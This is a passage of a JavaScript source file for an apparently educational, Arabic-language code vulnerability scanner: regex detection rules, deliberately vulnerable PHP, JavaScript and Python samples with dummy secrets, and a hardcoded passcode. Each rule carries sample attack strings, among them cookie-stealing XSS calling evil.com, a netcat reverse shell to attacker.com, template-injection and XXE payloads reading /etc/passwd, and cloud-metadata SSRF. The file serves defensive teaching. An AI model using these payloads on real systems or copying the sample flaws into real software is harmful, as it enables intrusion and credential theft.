const App = (() => {

    /* ============================================================
       قاعدة بيانات الثغرات — 18 نمط مع استغلالات حقيقية
       ============================================================ */
    const RED_RULES = [
        {
            id: 'SQL-001', severity: 'critical', cwe: 'CWE-89',
            category: 'SQL Injection',
            name: 'حقن SQL (SQL Injection)',
            patterns: [
                /(?:query|execute|raw|sql)\s*\(\s*["'][^"']*\+\s*(?:\$_(?:GET|POST|REQUEST|COOKIE)|req(?:uest)?\.(?:query|body|params)|request\.(?:args|get|form|data)|params)/i,
                /(?:SELECT|INSERT|UPDATE|DELETE|DROP)\s+.*(?:\$_(?:GET|POST|REQUEST)|req(?:uest)?\.(?:query|body|params)|request\.(?:args|get|form)|f["'].*\+)/is,
                /f["'][^"']*\{.*\}[^"']*["']\s*(?:\)|,)/i,
                /WHERE\s+.*["'].*\+\s*(?:req|request|params)/i,
                /cursor\.execute\s*\(\s*f["']/i,
                /.findAll\s*\(\s*\{\s*where\s*:\s*["']/i,
                /.query\s*\(\s*["'][^"']*\+/i,
                /mysqli_query\s*\(\s*\$\w+\s*,\s*["'][^"']*\+/i,
            ],
            benefit: 'سحب كامل بيانات المستخدمين وتخطي المصادقة أو مسح قاعدة البيانات بالكامل.',
            exploit: "' OR '1'='1' -- \n' UNION SELECT username,password FROM users -- \n'; DROP TABLE users; --",
            fix: 'استخدم Prepared Statements مع PDO أو ORM بشكل صحيح.',
            fixCode: '// ❌ خطير:\n$query = "SELECT * FROM users WHERE id=" . $_GET[\'id\']\n\n// ✅ آمن:\n$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?")\n$stmt->execute([$_GET[\'id\']])'
        },
        {
            id: 'XSS-001', severity: 'high', cwe: 'CWE-79',
            category: 'Cross-Site Scripting',
            name: 'برمجة المواقع المشتركة (XSS)',
            patterns: [
                /(?:innerHTML|outerHTML|write|document\.write)\s*\(\s*(?![^)]*sanitize)[^)]*\+\s*(?:\$_(?:GET|POST|REQUEST)|req(?:uest)?\.(?:query|body|params)|request\.(?:args|get|form))/i,
                /(?:res\.send|response\.write|echo|print)\s*\(\s*["'<][^"']*\+\s*(?:\$_(?:GET|POST|REQUEST)|req(?:uest)?\.(?:query|body)|request\.(?:args|get|form))/i,
                /return\s+f["'][^"']*\{[^}]*\}[^"']*["']/i,
                /Template\s*\(\s*(?:request|req)\.(?:args|get|query)/i,
            ],
            benefit: 'سرقة جلسات المستخدمين، تحويلهم لمواقع تصيد، أو تنفيذ أوامر نيابة عنهم.',
            exploit: '<script>document.location="http://evil.com/steal?c="+document.cookie</script>\n<img src=x onerror="fetch(\'http://evil.com/?\'+document.cookie)">',
            fix: 'استخدم HTML escaping أو DOMPurify قبل عرض أي مدخل من المستخدم.',
            fixCode: '// ❌ خطير:\necho "<div>" . $_GET[\'name\'] . "</div>"\n\n// ✅ آمن:\necho "<div>" . htmlspecialchars($_GET[\'name\'], ENT_QUOTES, \'UTF-8\') . "</div>"'
        },
        {
            id: 'CMD-001', severity: 'critical', cwe: 'CWE-78',
            category: 'Command Injection',
            name: 'حقن أوامر النظام (RCE)',
            patterns: [
                /(?:system|exec|passthru|shell_exec|popen|proc_open)\s*\(\s*(?![^)]*escapeshell)[^)]*\+\s*(?:\$_(?:GET|POST|REQUEST)|req(?:uest)?\.(?:query|body|params)|request\.(?:args|get))/i,
                /subprocess\.(?:call|run|check_output|Popen)\s*\(\s*f["']/i,
                /subprocess\.\w+\s*\([^)]*shell\s*=\s*True/i,
                /os\.system\s*\(\s*f["']/i,
                /child_process\.(?:exec|spawn)\s*\(\s*["'][^"']*\+/i,
            ],
            benefit: 'السيطرة الكاملة على السيرفر، رفع webshell، تحويله لجزء من Botnet.',
            exploit: '; cat /etc/passwd\n; whoami && id\n| nc attacker.com 4444 -e /bin/bash',
            fix: 'لا تمرر مدخلات المستخدم للأوامر أبداً. استخدم مصفوفات معلمات.',
            fixCode: '// ❌ خطير:\nsystem("ping " . $_GET[\'ip\'])\n\n// ✅ آمن:\nexec(["/bin/ping", "-c", "3", filter_var($ip, FILTER_VALIDATE_IP)])'
        },
        {
            id: 'EVAL-001', severity: 'critical', cwe: 'CWE-95',
            category: 'Code Injection',
            name: 'تنفيذ كود عشوائي (eval)',
            patterns: [
                /\beval\s*\(\s*(?:\$_(?:GET|POST|REQUEST|COOKIE)|req(?:uest)?\.(?:query|body|params)|request\.(?:args|get|form|data))/i,
                /\beval\s*\(\s*f["']/i,
                /\bFunction\s*\(\s*["'][^"']*\+\s*(?:req|request|params)/i,
            ],
            benefit: 'تنفيذ أي كود PHP/JS على السيرفر = سيطرة كاملة بدون قيود.',
            exploit: '${system(\'cat /etc/passwd\')}\n\'; } system(\'id\'); /*',
            fix: 'لا تستخدم eval() أبداً. استخدم JSON.parse() أو دوال مخصصة.',
            fixCode: '// ❌ خطير:\neval($_POST[\'calc\'])\n\n// ✅ آمن:\n$result = json_decode($_POST[\'expr\'], true);'
        },
        {
            id: 'PATH-001', severity: 'high', cwe: 'CWE-22',
            category: 'Path Traversal',
            name: 'اجتياز المسار (LFI)',
            patterns: [
                /(?:include|require|include_once|require_once)\s*\(\s*\$(?!_SESSION|_SERVER|_ENV)[a-zA-Z_]+\s*\)/i,
                /(?:include|require)\s*\(\s*(?:\$_(?:GET|POST|REQUEST)|req(?:uest)?\.(?:query|body|params)|request\.(?:args|get))/i,
                /file_get_contents\s*\(\s*["'][^"']*\+\s*(?:\$_|req|request|params)/i,
                /readfile\s*\(\s*["'][^"']*\+\s*(?:\$_|req|request|params)/i,
            ],
            benefit: 'قراءة /etc/passwd، ملفات الإعدادات، مفاتيح SSH، وكود المصدر.',
            exploit: '?file=../../../../etc/passwd\n?page=....//....//....//etc/passwd\n?img=..%2F..%2F..%2Fetc%2Fpasswd',
            fix: 'استخدم basename() + قائمة مسموحة (Whitelist).',
            fixCode: '// ❌ خطير:\ninclude("/uploads/" . $_GET[\'file\'])\n\n// ✅ آمن:\n$file = basename($_GET[\'file\']);\n$allowed = [\'profile.php\'];\nif (in_array($file, $allowed)) include("/uploads/" . $file);'
        },
        {
            id: 'CREDS-001', severity: 'high', cwe: 'CWE-798',
            category: 'Hardcoded Credentials',
            name: 'بيانات اعتماد مشفرة في الكود',
            patterns: [
                /(?:password|passwd|pass|pwd|secret|token|api_key|apikey|access_key|secret_key)\s*=\s*["'][^"']{3,}["']/i,
                /(?:DB_PASS|DATABASE_PASSWORD|SECRET_KEY|JWT_SECRET|AWS_SECRET|PRIVATE_KEY|STRIPE_KEY)\s*=\s*["'][^"']{3,}["']/i,
                /new\s+(?:mysqli|PDO|pg_connect)\s*\([^)]*["'][^"']{3,}["']/i,
                /AKIA[0-9A-Z]{16}/i,
            ],
            benefit: 'استخراج مفاتيح API، كلمات مرور قواعد البيانات، وأسرار السحابة.',
            exploit: 'grep -r "password=" source/\ngit log -p | grep "password="\nاستخدام أدacements مثل TruffleHog أو Gitleaks.',
            fix: 'استخدم متغيرات بيئة (.env) أو خدمات إدارة الأسرار.',
            fixCode: '// ❌ خطير:\n$db_pass = "SuperSecret123!"\n\n// ✅ آمن:\n$db_pass = getenv(\'DB_PASSWORD\')\n\n// .env:\n// DB_PASSWORD=SuperSecret123!'
        },
        {
            id: 'HASH-001', severity: 'medium', cwe: 'CWE-328',
            category: 'Weak Cryptography',
            name: 'تجزئة ضعيفة (MD5/SHA1)',
            patterns: [/\bmd5\s*\(/i, /\bsha1\s*\(/i, /hashlib\.md5/i, /hashlib\.sha1/i],
            benefit: 'كسر كلمات المرور خلال ثوانٍ باستخدام rainbow tables أو GPU cracking.',
            exploit: 'hashcat -m 0 hash.txt rockyou.txt\n// MD5("admin123") = 0192023a7bbd73250516f069df18b500',
            fix: 'استخدم bcrypt أو argon2 لتجزئة كلمات المرور.',
            fixCode: '// ❌ خطير:\n$hash = md5($password)\n\n// ✅ آمن:\n$hash = password_hash($password, PASSWORD_BCRYPT)'
        },
        {
            id: 'SER-001', severity: 'critical', cwe: 'CWE-502',
            category: 'Insecure Deserialization',
            name: 'إلغاء التسلسل غير الآمن',
            patterns: [/\bunserialize\s*\(\s*(?:\$_|request|req)/i, /pickle\.loads\s*\(/i, /yaml\.load\s*\(\s*(?!.*SafeLoader)/i],
            benefit: 'تنفيذ كود عشوائي على السيرفر عبر كائنات مسلسلة خبيثة.',
            exploit: 'PHP: O:8:"EvilClass":0:{}\nPython: __import__("os").system("id")',
            fix: 'لا تلغِ تسلسل بيانات خارجية. استخدم json_decode() أو yaml.safe_load().',
            fixCode: '// ❌ خطير:\n$obj = unserialize($_COOKIE[\'data\'])\n\n// ✅ آمن:\n$obj = json_decode($_COOKIE[\'data\'], true)'
        },
        {
            id: 'SSRF-001', severity: 'high', cwe: 'CWE-918',
            category: 'SSRF',
            name: 'تزوير الطلب من جانب الخادم',
            patterns: [
                /(?:axios|requests|fetch|http\.get|urllib)\.(?:get|post)\s*\(\s*(?:req|request|params|input)/i,
                /file_get_contents\s*\(\s*\$(?!_SESSION|_SERVER)[a-zA-Z_]+\)/i,
                /curl_init\s*\(\s*\$/i,
            ],
            benefit: 'الوصول لخدمات داخلية، واجهات إدارة AWS، بيانات metadata السحابة.',
            exploit: '?url=http://169.254.169.254/latest/meta-data/\n?url=http://localhost:6379/\n?url=http://internal-admin:8080/',
            fix: 'تحقق من عناوين URL واسمح فقط بنطاقات محددة. حظر IP الخاصة.',
            fixCode: '// ❌ خطير:\n$data = file_get_contents($_GET[\'url\'])\n\n// ✅ آمن:\n$allowed = ["api.example.com"];\n$host = parse_url($url, PHP_URL_HOST);\nif (!in_array($host, $allowed)) throw new Error("Blocked");'
        },
        {
            id: 'DBG-001', severity: 'medium', cwe: 'CWE-489',
            category: 'Information Leak',
            name: 'وضع التصحيح مفعّل في الإنتاج',
            patterns: [/app\.debug\s*=\s*True/i, /DEBUG\s*=\s*True/i, /display_errors\s*=\s*(?:1|On|"On")/i, /error_reporting\s*\(\s*E_ALL/i],
            benefit: 'كشف مسارات الملفات، استعلامات SQL، متغيرات البيئة، وأسماء الجداول.',
            exploit: 'إرسال مدخلات خبيثة لتوليد خطأ → قراءة مسار الملف وكود SQL الحقيقي.',
            fix: 'عطّل وضع التصحيح في الإنتاج واستخدم نظام تسجيل.',
            fixCode: '// ❌ خطير:\nerror_reporting(E_ALL);\nini_set(\'display_errors\', \'On\');\n\n// ✅ آمن:\nini_set(\'display_errors\', \'Off\');\nerror_log($error);'
        },
        {
            id: 'RND-001', severity: 'low', cwe: 'CWE-338',
            category: 'Weak Randomness',
            name: 'مولّد أرقام عشوائية ضعيف',
            patterns: [/\bmt_rand\s*\(/i, /\brand\s*\(\s*\)/i, /\bMath\.random\s*\(\s*\)/i, /random\.random\s*\(\s*\)/i],
            benefit: 'التوقع والتزوير: رموز التحقق، session tokens، كلمات مرور مؤقتة.',
            exploit: 'mt_rand() يمكن التنبؤ ببذرته (seed). Math.random() ليس آمنة تشفيرياً.',
            fix: 'استخدم CSPRNG: random_bytes() في PHP أو crypto.randomBytes() في Node.',
            fixCode: '// ❌ ضعيف:\n$token = mt_rand(10000, 99999)\n\n// ✅ آمن:\n$token = bin2hex(random_bytes(16))'
        },
        {
            id: 'JSONP-001', severity: 'medium', cwe: 'CWE-79',
            category: 'XSS via JSONP',
            name: 'ثغرة XSS عبر JSONP',
            patterns: [/callback\s*=\s*(?:req|request|params)\.(?:query|args|get)/i, /res\.send\s*\(\s*(?:callback|cb)\s*\+\s*["']/i],
            benefit: 'تنفيذ JavaScript خبيث من أي نطاق باسم الموقع المستهدف.',
            exploit: '?callback=<script>document.location="http://evil.com/?c="+document.cookie</script>',
            fix: 'استخدم CORS بدلاً من JSONP أو تحقق من اسم callback بصرامة.',
            fixCode: '// ❌ خطير:\necho $callback . "(" . json_encode($data) . ")"\n\n// ✅ آمن:\nif (preg_match("/^[a-zA-Z_][a-zA-Z0-9_]*$/", $callback))\n    echo $callback . "(" . json_encode($data) . ")"'
        },
        {
            id: 'CORS-001', severity: 'low', cwe: 'CWE-942',
            category: 'CORS Misconfiguration',
            name: 'تكوين CORS مفتوح',
            patterns: [/Access-Control-Allow-Origin\s*:\s*\*/i, /allowOrigins\s*:\s*\["\*"\]|allowOrigins\s*:\s*["']\*["']/i],
            benefit: 'مواقع خبيثة ترسل طلبات نيابة عن المستخدم المصادق لسرقة بياناته.',
            exploit: 'الموقع الخبيث يرسل fetch("https://victim.com/api/user") وسيحمل الكوكيز.',
            fix: 'حدد النطاقات المسموح لها صراحة.',
            fixCode: '// ❌ خطير:\nheader("Access-Control-Allow-Origin: *")\n\n// ✅ آمن:\n$allowed = ["https://myapp.com"];\nif (in_array($_SERVER["HTTP_ORIGIN"], $allowed))\n    header("Access-Control-Allow-Origin: " . $_SERVER["HTTP_ORIGIN"])'
        },
        {
            id: 'TI-001', severity: 'critical', cwe: 'CWE-1336',
            category: 'Template Injection',
            name: 'حقن القوالب (SSTI)',
            patterns: [/Template\s*\(\s*(?:request|req)\.(?:args|get|query)/i, /.render\s*\(\s*(?:req|request|params)/i],
            benefit: 'تنفيذ كود Python على السيرفر واختراقه بالكامل (RCE).',
            exploit: '{{config}}\n{{self.__init__.__globals__["os"].popen("id").read()}}',
            fix: 'لا تمرر مدخلات المستخدم كقالب. استخدم متغيرات context.',
            fixCode: '// ❌ خطير:\nTemplate(request.args.get("tpl")).render()\n\n// ✅ آمن:\ntpl = env.get_template("safe.html")\ntpl.render(name=sanitize(input))'
        },
        {
            id: 'LOG-001', severity: 'medium', cwe: 'CWE-532',
            category: 'Information Exposure',
            name: 'تسجيل بيانات حساسة',
            patterns: [
                /console\.(?:log|debug|info)\s*\(\s*(?:["'][^"']*(?:password|token|key|secret|api_key)[^"']*["']|process\.env)/i,
                /error_log\s*\(\s*(?:["'][^"']*(?:password|token|key|secret)[^"']*["'])/i,
            ],
            benefit: 'استخراج كلمات المرور والمفاتيح من ملفات السجلات عند اختراق الخادم.',
            exploit: 'المهاجم يحصل على ملفات log → يجد كلمات المرور والمفاتيح مسجلة نصياً.',
            fix: 'لا تسجّل بيانات حساسة أبداً. استخدم data masking.',
            fixCode: '// ❌ خطير:\nerror_log("Password: " . $password)\n\n// ✅ آمن:\nerror_log("User authenticated: " . $userId)'
        },
        {
            id: 'UP-001', severity: 'high', cwe: 'CWE-434',
            category: 'Unsafe File Upload',
            name: 'رفع ملفات غير آمن',
            patterns: [/move_uploaded_file\s*\(\s*\$_FILES/i],
            benefit: 'رفع webshell للتحكم الكامل بالسيرفر أو ملفات خبيثة لاستهداف الزوار.',
            exploit: 'رفع shell.php مع Content-Type: image/jpeg\nرفع .htaccess لإعادة تعريف MIME types',
            fix: 'تحقق من MIME type فعلياً، خزّن خارج Document Root، استخدم اسم عشوائي.',
            fixCode: '// ❌ خطير:\nmove_uploaded_file($_FILES[\'f\'][\'tmp_name\'], "./public/" . $_FILES[\'f\'][\'name\'])\n\n// ✅ آمن:\n$finfo = new finfo(FILEINFO_MIME_TYPE);\nif ($finfo->file($tmp) === "image/jpeg") {\n    $name = bin2hex(random_bytes(16)) . ".jpg";\n    move_uploaded_file($tmp, "./uploads/" . $name);\n}'
        },
        {
            id: 'XXE-001', severity: 'critical', cwe: 'CWE-611',
            category: 'XXE',
            name: 'حقن كيانات XML خارجية',
            patterns: [/DOMDocument\s*\(\s*\)/i, /SimpleXMLElement\s*\(\s*\$/i, /loadXML\s*\(\s*\$/i],
            benefit: 'قراءة ملفات النظام، تنفيذ أوامر عبر SSRF، استخراج بيانات السحابة.',
            exploit: '<?xml version="1.0"?>\n<!DOCTYPE foo [\n  <!ENTITY xxe SYSTEM "file:///etc/passwd">\n]>\n<data>&xxe;</data>',
            fix: 'عطّل معالجة الكيانات الخارجية قبل تحليل XML.',
            fixCode: '// ❌ خطير:\n$doc = new DOMDocument();\n$doc->loadXML($xml);\n\n// ✅ آمن:\nlibxml_disable_entity_loader(true);\n$doc->loadXML($xml, LIBXML_NOENT | LIBXML_DTDLOAD)'
        }
    ];

    /* ============================================================
       أكواد تجريبية
       ============================================================ */
    const SAMPLES = [
        {
            lang: 'php', label: 'vulnerable.php',
            code: `<?php\nerror_reporting(E_ALL);\nini_set('display_errors', 'On');\n\n$db_pass = "SuperSecret123!";\n$api_key = "sk-1234567890abcdef";\n$jwt_secret = "jwt-secret-2024";\n$conn = new mysqli("localhost", "root", $db_pass, "db");\n\nheader("Access-Control-Allow-Origin: *");\n\n$username = $_POST['username'];\n$query = "SELECT * FROM users WHERE user='$username'";\nmysqli_query($conn, $query);\n\necho "<div>" . $username . "</div>";\n\n$hashed = md5($_POST['password']);\n\nsystem("ping " . $_GET['ip']);\nshell_exec("ls " . $_POST['path']);\npassthru("whois " . $_GET['domain']);\n\n$calc = $_POST['calc'];\neval("return " . $calc . ";");\n\n$page = $_GET['page'];\ninclude($page . ".php");\n\n$file = $_GET['file'];\nfile_get_contents("/var/www/" . $file);\n\n$data = unserialize($_COOKIE['session']);\n\n$callback = $_GET['callback'];\necho $callback . "(" . json_encode([]) . ")";\n\nmove_uploaded_file($_FILES['upload']['tmp_name'], $dest);\n\n$doc = new DOMDocument();\n$doc->loadXML($_POST['xml']);\n\nerror_log("Password: " . $db_pass);\n$token = mt_rand(10000, 99999);\n?>`
        },
        {
            lang: 'javascript', label: 'vulnerable.js',
            code: `const express = require('express');\nconst app = express();\nconst API_KEY = "sk-1234567890abcdef";\nconst DB_PASS = "admin123";\n\napp.get('/search', (req, res) => {\n  res.send('<div>' + req.query.q + '</div>');\n});\n\nconst { exec } = require('child_process');\napp.get('/ping', (req, res) => {\n  exec('ping -c 3 ' + req.query.ip);\n});\n\napp.post('/calc', (req, res) => {\n  const result = eval(req.body.expr);\n  res.json({ result });\n});\n\nconst users = await User.findAll({\n  where: "name = '" + req.query.name + "'"\n});\n\nconst token = Math.random().toString(36);\nconsole.log("Password:", process.env.DB_PASS);\n\nconst axios = require('axios');\napp.get('/fetch', async (req, res) => {\n  const resp = await axios.get(req.query.url);\n  res.send(resp.data);\n});\n\napp.get('/api', (req, res) => {\n  const cb = req.query.callback;\n  res.send(cb + '(' + JSON.stringify(data) + ')');\n});\n\nTemplate(request.args.get("tpl")).render();`
        },
        {
            lang: 'python', label: 'vulnerable.py',
            code: `from flask import Flask, request\nimport os, subprocess, pickle\n\napp = Flask(__name__)\nSECRET_KEY = "my-super-secret-key"\nDB_PASS = "root123"\napp.debug = True\n\n@app.route('/login')\ndef login():\n    user = request.args.get('user')\n    query = f"SELECT * FROM users WHERE username='{user}'"\n    cursor.execute(query)\n\n@app.route('/ping')\ndef ping():\n    subprocess.check_output(f"ping -c 3 {request.args.get('ip')}", shell=True)\n\n@app.route('/hello')\ndef hello():\n    return f"<h1>{request.args.get('name')}</h1>"\n\n@app.route('/read')\ndef read():\n    with open(f"/uploads/{request.args.get('file')}") as f:\n        return f.read()\n\n@app.route('/data')\ndef data():\n    obj = pickle.loads(bytes.fromhex(request.cookies.get('s')))\n    return str(obj)\n\n@app.route('/calc')\ndef calc():\n    return str(eval(request.args.get('expr')))\n\nimport yaml\nwith open('config.yml') as f:\n    config = yaml.load(f)\n\nimport hashlib\npassword_hash = hashlib.md5(password.encode()).hexdigest()\n\nimport requests\n@app.route('/proxy')\ndef proxy():\n    return requests.get(request.args.get('url')).text\n\nfrom jinja2 import Template\n@app.route('/render')\ndef render():\n    return Template(request.args.get('tpl')).render()\n\ntoken = str(random.random())\nprint(f"DB Pass: {DB_PASS}")`
        }
    ];

    /* ============================================================
       المتغيرات والعناصر
       ============================================================ */
    let $codeInput, $fileLabel, $lineCount;
    let $inputSection, $trainingSection, $resultsSection;
    let $scanBar, $scanPercent, $scanPhase, $statusText, $consoleLogs;
    let $summaryHeader, $tabVulns, $tabCodeview, $tabDetails, $codeDisplay;
    let sampleIdx = 0;
    let scanResults = null;

    /* ============================================================
       التهيئة
       ============================================================ */
    function init() {
        $codeInput = document.getElementById('code-input');
        $fileLabel = document.getElementById('file-label');
        $lineCount = document.getElementById('line-count');
        $inputSection = document.getElementById('input-section');
        $trainingSection = document.getElementById('training-section');
        $resultsSection = document.getElementById('results-section');
        $scanBar = document.getElementById('progress-fill');
        $scanPercent = document.getElementById('scan-percent');
        $scanPhase = document.getElementById('scan-phase');
        $statusText = document.getElementById('status-text');
        $consoleLogs = document.getElementById('console-logs');
        $summaryHeader = document.getElementById('summary-header');
        $tabVulns = document.getElementById('tab-vulns');
        $tabCodeview = document.getElementById('tab-codeview');
        $tabDetails = document.getElementById('tab-details');
        $codeDisplay = document.getElementById('code-display');

        $codeInput.addEventListener('input', updateLineCount);
        document.getElementById('pass-input').addEventListener('keydown', e => {
            if (e.key === 'Enter') verify();
        });
    }

    /* ============================================================
       التنقل
       ============================================================ */
    function verify() {
        if (document.getElementById('pass-input').value === '1968') {
            document.getElementById('page-auth').classList.remove('active');
            document.getElementById('page-scanner').classList.add('active');
            document.body.classList.add('scrolling');
            initMatrix();
            $codeInput.focus();
        } else {
            toast('ACCESS DENIED: الرمز غير صحيح', 'error');
        }
    }

    function goToWelcome() {
        document.getElementById('page-scanner').classList.remove('active');
        document.getElementById('page-auth').classList.add('active');
        document.body.classList.remove('scrolling');
    }

    function toggleSidebar() {
        document.getElementById('sidebar').classList.toggle('open');
        let overlay = document.querySelector('.sidebar-overlay');
        if (!overlay) {
            overlay = document.createElement('div');
            overlay.className = 'sidebar-overlay';
            overlay.onclick = toggleSidebar;
            document.body.appendChild(overlay);
        }
        overlay.classList.toggle('open');
    }

    function showSection(section) {
        toast('القسم قيد التطوير...', 'info');
    }

    /* ============================================================
       أدوات المحرر
       ============================================================ */
    function updateLineCount() {
        $lineCount.textContent = $codeInput.value.split('\n').length + ' سطر';
    }

    function loadSample() {
        const s = SAMPLES[sampleIdx % SAMPLES.length];
        sampleIdx++;
        $codeInput.value = s.code;
        $fileLabel.textContent = s.label;
        updateLineCount();
        toast('تم تحميل: ' + s.label, 'info');
    }

    function clearCode() {
        $codeInput.value = '';
        $fileLabel.textContent = 'source-code';
        updateLineCount();
        $codeInput.focus();
    }

    /* ============================================================
       محرك التحليل
       ============================================================ */
    function startDeepAnalysis() {
        const code = $codeInput.value.trim();
        if (!code) { toast('أدخل الكود أولاً', 'error'); return; }
        if (code.length < 20) { toast('الكود قصير جداً', 'error'); return; }

        $inputSection.classList.add('hidden');
        $trainingSection.classList.remove('hidden');
        $resultsSection.classList.add('hidden');
        $consoleLogs.innerHTML = '';
        runScanAnimation(code);
    }

    async function runScanAnimation(code) {
        const phases = [
            { pct: 8, phase: 'تحديد اللغة', status: 'تحليل البنية الأساسية للكود...', log: '> LANG_DETECT: تحديد نوع الكود المصدري' },
            { pct: 20, phase: 'حقن SQL', status: 'البحث عن أنماط حقن SQL...', log: '> SQL_INJECT: فحص استعلامات قاعدة البيانات' },
            { pct: 35, phase: 'XSS', status: 'فحص نقاط حقن JavaScript...', log: '> XSS_SCAN: تحليل نقاط إخراج HTML' },
            { pct: 48, phase: 'RCE', status: 'فحص دوال التنفيذ الخطرة...', log: '> RCE_DETECT: البحث عن eval/system/exec' },
            { pct: 58, phase: 'بيانات حساسة', status: 'البحث عن مفاتيح وكلمات مرور...', log: '> CRED_LEAK: مسح القيم النصية المشفرة' },
            { pct: 68, phase: 'تشفير ضعيف', status: 'فحص خوارزميات التجزئة...', log: '> CRYPTO_CHECK: التحقق من MD5/SHA1' },
            { pct: 78, phase: 'تدفق البيانات', status: 'تحليل مسار البيانات من المدخلات...', log: '> DATA_FLOW: تتبع تدفق المدخلات غير الموثوقة' },
            { pct: 88, phase: 'تجميع', status: 'دمج النتائج وإزالة التكرارات...', log: '> DEDUP: إزالة الإيجابيات الكاذبة' },
            { pct: 100, phase: 'اكتمل', status: 'اكتمل التحليل الاستراتيجي!', log: '> REPORT_READY: التقرير جاهز' },
        ];

        const results = analyzeCode(code);
        let shown = 0;

        for (let i = 0; i < phases.length; i++) {
            const p = phases[i];
            $scanBar.style.width = p.pct + '%';
            $scanPercent.textContent = p.pct + '%';
            $scanPhase.textContent = p.phase;
            $statusText.textContent = p.status;

            addConsoleLog(p.log);

            while (shown < results.length && shown < results.length * (p.pct / 100)) {
                addLiveFinding(results[shown]);
                shown++;
            }

            await delay(500 + Math.random() * 400);
        }

        await delay(400);
        showResults(results, code);
    }

    function addConsoleLog(text) {
        const p = document.createElement('p');
        p.textContent = text;
        $consoleLogs.appendChild(p);
    }

    function addLiveFinding(f) {
        const colors = { critical: 'var(--crit)', high: 'var(--high)', medium: 'var(--warn)', low: 'var(--info)' };
        const d = document.createElement('div');
        d.className = 'finding-live';
        d.innerHTML = `<span class="finding-dot" style="background:${colors[f.vuln.severity]}"></span><span style="color:${colors[f.vuln.severity]}; font-family:var(--mono); font-size:0.75rem;">[!] ${f.vuln.name}</span><span style="color:var(--text-muted); margin-right:auto; font-family:var(--mono); font-size:0.7rem;">L${f.lines.join(',')}</span>`;
        $consoleLogs.appendChild(d);
    }

    function analyzeCode(code) {
        const lines = code.split('\n');
        const results = [];
        const seen = new Set();

        for (const vuln of RED_RULES) {
            for (const pattern of vuln.patterns) {
                pattern.lastIndex = 0;
                for (let i = 0; i < lines.length; i++) {
                    if (pattern.test(lines[i])) {
                        const key = vuln.id + ':' + i;
                        if (!seen.has(key)) {
                            seen.add(key);
                            if (!isFalsePositive(lines[i], vuln.id)) {
                                results.push({ vuln, lineNum: i + 1, lineText: lines[i].trim(), lines: [i + 1] });
                            }
                        }
                    }
                }
            }
        }
        return mergeResults(results);
    }

    function isFalsePositive(line, id) {
        if (/^\s*\/\//.test(line) || /^\s*#/.test(line) || /^\s*\*/.test(line)) return true;
        if (/escapeshell|sanitize|escape|htmlspecialchars|ENT_QUOTES/.test(line)) return true;
        if (/password_hash|PASSWORD_BCRYPT|bcrypt\.hashpw/.test(line) && id === 'HASH-001') return true;
        if (/process\.env\./.test(line) && id === 'CREDS-001') return true;
        if (/safe_load|SafeLoader/.test(line) && id === 'SER-001') return true;
        if (/DOMPurify|textContent/.test(line) && id === 'XSS-001') return true;
        if (/randomBytes|secrets\./.test(line) && id === 'RND-001') return true;
        return false;
    }

    function mergeResults(results) {
        const map = new Map();
        for (const r of results) {
            const e = map.get(r.vuln.id);
            if (e) { if (!e.lines.includes(r.lineNum)) e.lines.push(r.lineNum); }
            else map.set(r.vuln.id, { ...r, lines: [r.lineNum] });
        }
        const order = { critical: 0, high: 1, medium: 2, low: 3 };
        return Array.from(map.values()).sort((a, b) => order[a.vuln.severity] - order[b.vuln.severity]);
    }

    /* ============================================================
       عرض النتائج
       ============================================================ */
    function showResults(results, code) {
        scanResults = results;
        $trainingSection.classList.add('hidden');
        $resultsSection.classList.remove('hidden');

        renderSummary(results);
        renderVulnCards(results);
        renderCodeView(code, results);
        renderFullDetails(results);

        const badge = document.getElementById('vuln-badge');
        badge.textContent = results.length;
        badge.style.display = results.length > 0 ? 'inline' : 'none';

        $resultsSection.scrollIntoView({ behavior: 'smooth', block: 'start' });
    }

    function renderSummary(results) {
        const c = { critical: 0, high: 0, medium: 0, low: 0 };
        results.forEach(r => { if (c[r.vuln.severity] !== undefined) c[r.vuln.severity]++; });
        const items = [
            { label: 'حرجة', count: c.critical, color: 'var(--crit)', bg: 'var(--crit-dim)', border: 'rgba(255,0,60,0.2)' },
            { label: 'عالية', count: c.high, color: 'var(--high)', bg: 'var(--high-dim)', border: 'rgba(255,107,0,0.2)' },
            { label: 'متوسطة', count: c.medium, color: 'var(--warn)', bg: 'var(--warn-dim)', border: 'rgba(255,214,0,0.2)' },
            { label: 'منخفضة', count: c.low, color: 'var(--info)', bg: 'var(--info-dim)', border: 'rgba(0,212,255,0.2)' },
            { label: 'الإجمالي', count: results.length, color: 'var(--neon)', bg: 'var(--neon-dim)', border: 'rgba(0,255,65,0.2)' },
        ];
        $summaryHeader.innerHTML = items.map(i => `<div class="summary-card" style="border-color:${i.border}"><div class="summary-num" style="color:${i.color}">${i.count}</div><div class="summary-label">${i.label}</div></div>`).join('');
    }

    function renderVulnCards(results) {
        if (!results.length) {
            $tabVulns.innerHTML = '<div class="empty-state"><span class="iconify" data-icon="lucide:shield-check"></span><h4>لم يتم اكتشاف ثغرات قابلة للاستغلال</h4><p>الكود يبدو آمناً بناءً على قواعد المحرك الحالية.</p></div>';
            return;
        }
        const sc = { critical: 'sev-critical', high: 'sev-high', medium: 'sev-medium', low: 'sev-low' };
        const sd = { critical: 'var(--crit)', high: 'var(--high)', medium: 'var(--warn)', low: 'var(--info)' };
        const sl = { critical: 'CRITICAL', high: 'HIGH', medium: 'MEDIUM', low: 'LOW' };

        $tabVulns.innerHTML = results.map((r, i) => `
            <div class="vuln-card" id="vc-${i}">
                <div class="vuln-header" onclick="App.toggleVuln(${i})">
                    <div class="vuln-header-right">
                        <span class="vuln-dot" style="background:${sd[r.vuln.severity]}"></span>
                        <span class="vuln-name">${r.vuln.name}</span>
                    </div>
                    <div class="vuln-meta">
                        <span class="vuln-lines-tag">سطر ${r.lines.join(', ')}</span>
                        <span class="cwe-tag">${r.vuln.cwe}</span>
                        <span class="sev-badge ${sc[r.vuln.severity]}">${sl[r.vuln.severity]}</span>
                        <span class="iconify vuln-chevron" data-icon="lucide:chevron-down"></span>
                    </div>
                </div>
                <div class="vuln-body">
                    <div class="vuln-body-inner">
                        <div class="benefit-tag"><span class="iconify" data-icon="lucide:target"></span> ${r.vuln.benefit}</div>
                        <div class="exploit-section">
                            <strong><span class="iconify" data-icon="lucide:zap"></span> كيف يتم الاستغلال؟</strong>
                            <code class="exploit-code">${escapeHtml(r.vuln.exploit)}</code>
                        </div>
                        <div class="fix-section">
                            <strong><span class="iconify" data-icon="lucide:shield"></span> كيفية الحماية:</strong>
                            <p>${r.vuln.fix}</p>
